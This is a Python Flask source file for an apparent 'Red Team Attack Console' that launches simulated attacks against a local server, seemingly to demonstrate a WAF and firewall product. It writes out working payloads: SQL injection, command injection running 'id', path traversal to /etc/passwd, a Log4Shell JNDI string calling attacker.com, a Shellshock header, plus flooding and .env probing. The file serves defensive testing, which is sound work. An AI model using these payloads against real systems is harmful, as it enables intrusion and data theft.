from flask import Flask, request, jsonify, render_template_string
import os
import time
import subprocess
import requests

app = Flask(__name__)
URL = "https://localhost:443"

ATTACK_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>Guardian 🛡️ Red Team Attack Center</title>
    <style>
        body { background-color: #0d1117; color: #c9d1d9; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif; margin: 0; padding: 20px; }
        h1 { color: #ff7b72; text-align: center; }
        .container { max-width: 900px; margin: 0 auto; }
        .controls { background: #161b22; padding: 20px; border-radius: 6px; border: 1px solid #30363d; margin-bottom: 20px; }
        input[type="text"] { background: #0d1117; color: #c9d1d9; border: 1px solid #30363d; padding: 8px; border-radius: 4px; width: 250px; }
        button { background: #238636; color: white; border: none; padding: 10px 15px; border-radius: 4px; cursor: pointer; font-weight: bold; margin-right: 10px; margin-top: 10px; }
        button.danger { background: #da3633; }
        button:hover { opacity: 0.8; }
        #log { background: #000; color: #0f0; font-family: monospace; padding: 15px; height: 300px; overflow-y: scroll; border-radius: 6px; border: 1px solid #30363d; white-space: pre-wrap; }
    </style>
    <script>
        async function launchAttack(type) {
            const ip = document.getElementById('spoof_ip').value;
            const logBox = document.getElementById('log');
            logBox.innerHTML += `[${new Date().toLocaleTimeString()}] Firing ${type} attack from IP ${ip}...\\n`;
            logBox.scrollTop = logBox.scrollHeight;
            
            try {
                const response = await fetch('/api/attack', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ type: type, spoof_ip: ip })
                });
                const data = await response.json();
                
                let color = data.success ? '#ff7b72' : '#3fb950';
                if (data.tarpit) color = '#d29922';
                
                logBox.innerHTML += `<span style="color:${color};">> Result: ${data.message} (${data.duration}s)</span>\\n\\n`;
                logBox.scrollTop = logBox.scrollHeight;
            } catch (err) {
                logBox.innerHTML += `<span style="color:red">> Error: Could not connect to Attack Engine</span>\\n\\n`;
            }
        }
    </script>
</head>
<body>
    <div class="container">
        <h1>🗡️ RED TEAM ATTACK CONSOLE</h1>
        <div class="controls">
            <label>Spoofed Source IP (Distributed Attack):</label><br>
            <input type="text" id="spoof_ip" value="10.0.0.99"><br>
            
            <h3 style="margin-bottom: 5px; color: #a272ff;">Stage 1 (ML Engine) Client Simulators</h3>
            <button class="danger" onclick="launchAttack('cli_curl')">cURL Request</button>
            <button class="danger" onclick="launchAttack('cli_wget')">Wget Request</button>
            <button class="danger" onclick="launchAttack('cli_python')">Python Request</button>
            <button class="danger" onclick="launchAttack('cli_axios')">Node.js Axios</button><br>
            <button class="danger" style="background: #0088cc;" onclick="launchAttack('browser_chrome')">Legit Browser (Chrome)</button><br>

            <h3 style="margin-bottom: 5px; color: #58a6ff;">Stage 3 (Payload WAF) Arrays</h3>
            <button class="danger" onclick="launchAttack('sqli')">SQL Injection</button>
            <button class="danger" onclick="launchAttack('xss')">Cross-Site Scripting</button>
            <button class="danger" onclick="launchAttack('cmdi')">Command Injection (RCE)</button>
            <button class="danger" onclick="launchAttack('lfi')">Path Traversal (LFI)</button><br>
            <button class="danger" onclick="launchAttack('log4j')">Log4Shell (JNDI)</button>
            <button class="danger" onclick="launchAttack('shellshock')">Shellshock (Bash)</button>
            <button class="danger" onclick="launchAttack('nosqli')">NoSQL Injection</button>
            <button class="danger" onclick="launchAttack('scanner')">Scanner Fingerprint (sqlmap)</button><br>

            <h3 style="margin-bottom: 5px; color: #d29922;">Stage 2 (Behavior Analysis) Traps</h3>
            <button class="danger" onclick="launchAttack('dirbust')">Directory Busting (404 Limit)</button>
            <button class="danger" onclick="launchAttack('flood')">Volumetric DDoS Flood</button>
            <button class="danger" onclick="launchAttack('api_scrape')">Rapid API Scraper</button>
            <button class="danger" onclick="launchAttack('probing')">Sequential Enumeration</button><br>

            <h3 style="margin-bottom: 5px; color: #ff7b72;">Stage 4 Target Defenses</h3>
            <button class="danger" onclick="launchAttack('threat_intel')">Trigger Threat Intel Database</button>
        </div>
        <h3>Live Terminal Status</h3>
        <div id="log">Console Ready.\\nWaiting for commands...\\n\\n</div>
    </div>
</html>
"""

def execute_playwright_test(attack_type, spoof_ip):
    start = time.time()
    tarpit_triggered = False
    success = False
    msg = ""

    # Register the spoofed IP with the Dashboard side-channel (allows Stage 1 observation)
    try:
        requests.post("http://localhost:8080/api/register_spoof", json={"ip": spoof_ip}, timeout=1)
        # HANDSHAKE DELAY: Give the kernel 200ms to sync the new identity before firing
        time.sleep(0.2)
    except:
        pass

    # CLI tools logic
    cli_commands = {
        'cli_curl': ["curl", "-k", "-s", "-o", "/dev/null", "-w", "%{http_code}", "-H", f"X-Demo-Spoof-IP: {spoof_ip}", "--max-time", "3", URL],
        'cli_wget': ["wget", "--no-check-certificate", "-S", "--spider", "--header", f"X-Demo-Spoof-IP: {spoof_ip}", "--timeout=3", URL],
        'cli_python': ["python3", "-c", 
            "import requests, urllib3; urllib3.disable_warnings();\n"
            "try:\n"
            f"    r = requests.get('{URL}', headers={{'X-Demo-Spoof-IP': '{spoof_ip}'}}, verify=False, timeout=5)\n"
            "    print(r.status_code)\n"
            "except Exception as e:\n"
            "    print(f'Connection failed: {str(e).splitlines()[0]}')"],
        'cli_axios': ["node", "-e", f"const https = require('https'); const options = {{rejectUnauthorized: false, timeout: 3000, headers: {{'X-Demo-Spoof-IP': '{spoof_ip}'}} }}; https.get('{URL}', options, (res) => {{ console.log(res.statusCode); }}).on('error', (e)=>{{ console.error(e.message); }});"]
    }

    if attack_type in cli_commands:
        try:
            res = subprocess.run(cli_commands[attack_type], capture_output=True, text=True, timeout=7)
            stdout_data = res.stdout.strip()
            stderr_data = res.stderr.strip()
            
            # Wget returns info in stderr, curl/python in stdout
            output = stdout_data if stdout_data else stderr_data
            success = res.returncode == 0
            
            if success:
                status = stdout_data if stdout_data.isdigit() else "200"
                msg = f"HTTP STATUS: {status} (Request Successful)"
            else:
                msg = f"TOOL ERROR: {output[:200]}" if output else "ERROR: Connection closed by remote host (000)"
            
            return {"success": success, "message": msg, "duration": round(time.time() - start, 2), "tarpit": False}
        except subprocess.TimeoutExpired:
            return {"success": False, "message": "ERROR: Request Timed Out (No response)", "duration": round(time.time() - start, 2), "tarpit": True}

    # Browser tools logic
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return {"success": False, "message": "Playwright missing. Run pip install playwright", "duration": 0}
        
    with sync_playwright() as p:
        browser_type = p.firefox if attack_type == 'browser_firefox' else p.chromium
        browser = browser_type.launch()
        context = browser.new_context(ignore_https_errors=True, extra_http_headers={"X-Demo-Spoof-IP": spoof_ip})
        page = context.new_page()
        
        try:
            response = None
            if attack_type == 'browser_chrome' or attack_type == 'browser_firefox':
                response = page.goto(URL, timeout=5000)
                msg = "Legitimate session established."
                success = True
                
            elif attack_type == 'sqli':
                response = page.goto(f"{URL}/search?q=' OR 1=1 --", timeout=5000)
                success = "Th3_Sup3r_S3cr3t_M4st3rP4ss!" in page.content()
                msg = "Data Leaked (Vulnerability Confirmed)" if success else "Search results returned."
                
            elif attack_type == 'xss':
                page.goto(URL, timeout=5000)
                page.evaluate(f"fetch('{URL}/submit', {{ method: 'POST', body: 'comment=<script>' }})")
                response = page.goto(f"{URL}/submit", timeout=5000)
                success = "<script>" in page.content()
                msg = "Script injected successfully" if success else "Payload filtered."
                
            elif attack_type == 'cmdi':
                response = page.goto(f"{URL}/api/ping?host=127.0.0.1; id", timeout=5000)
                success = "uid=" in page.content()
                msg = "Command Executed (RCE Confirmed)" if success else "Command failed."
                
            elif attack_type == 'lfi':
                response = page.goto(f"{URL}/api/download?file=../../../etc/passwd", timeout=5000)
                success = "root:x:0:0" in page.content()
                msg = "Sensitive file retrieved" if success else "Access denied."

            elif attack_type == 'log4j':
                context.set_extra_http_headers({"User-Agent": "${jndi:ldap://attacker.com/a}"})
                response = page.goto(URL, timeout=5000)
                msg, success = "Log4j payload sent.", True

            elif attack_type == 'shellshock':
                context.set_extra_http_headers({"User-Agent": "() { :; }; /bin/sh -c 'echo hacked'"})
                response = page.goto(URL, timeout=5000)
                msg, success = "Shellshock payload sent.", True

            elif attack_type == 'flood':
                for _ in range(5): page.goto(URL, timeout=1000)
                response = page.goto(URL, timeout=2000)
                msg, success = "Flood attack completed.", True

            elif attack_type == 'dirbust':
                for i in range(5): 
                    try: page.goto(f"{URL}/admin_{i}", timeout=1000)
                    except: pass
                response = page.goto(URL, timeout=5000)
                msg, success = "Directory busting (404 sequence) completed.", True
                
            elif attack_type == 'api_scrape':
                for _ in range(8):
                    page.goto(f"{URL}/api/data", timeout=1000)
                response = page.goto(URL, timeout=5000)
                msg, success = "Rapid API scraping completed.", True

            elif attack_type == 'probing':
                paths = ["/config", "/backup", "/.env", "/settings", "/logs"]
                for p in paths:
                    try: page.goto(f"{URL}{p}", timeout=1000)
                    except: pass
                response = page.goto(URL, timeout=5000)
                msg, success = "Sequential probing completed.", True

            else:
                response = page.goto(URL, timeout=5000)
                msg, success = "Attack vector deployed.", True

            status = response.status if response else "???"
            msg = f"HTTP {status} - {msg}"

        except Exception as e:
            err_str = str(e).splitlines()[0]
            if "chrome-error" in err_str or "Navigation failed" in err_str:
                msg = "🚨 ATTACK NEUTRALIZED BY KERNEL FIREWALL (IP BANNED)"
            else:
                msg = f"CONNECTION FAILED: {err_str}"
            success = False
            
        duration = round(time.time() - start, 2)
        if duration > 4.0 and not success:
            tarpit_triggered = True
            msg = "ERROR: Request timed out after 5 seconds."
            
        browser.close()
        return {"success": success, "message": msg, "duration": duration, "tarpit": tarpit_triggered}

@app.route('/')
def index():
    return render_template_string(ATTACK_HTML)

@app.route('/api/attack', methods=['POST'])
def launch():
    data = request.json
    result = execute_playwright_test(data['type'], data['spoof_ip'])
    return jsonify(result)

if __name__ == '__main__':
    print("[*] Starting Red Team Console on Port 5050...")
    print("    Visit http://127.0.0.1:5050 to launch attacks!")
    app.run(host='0.0.0.0', port=5050)
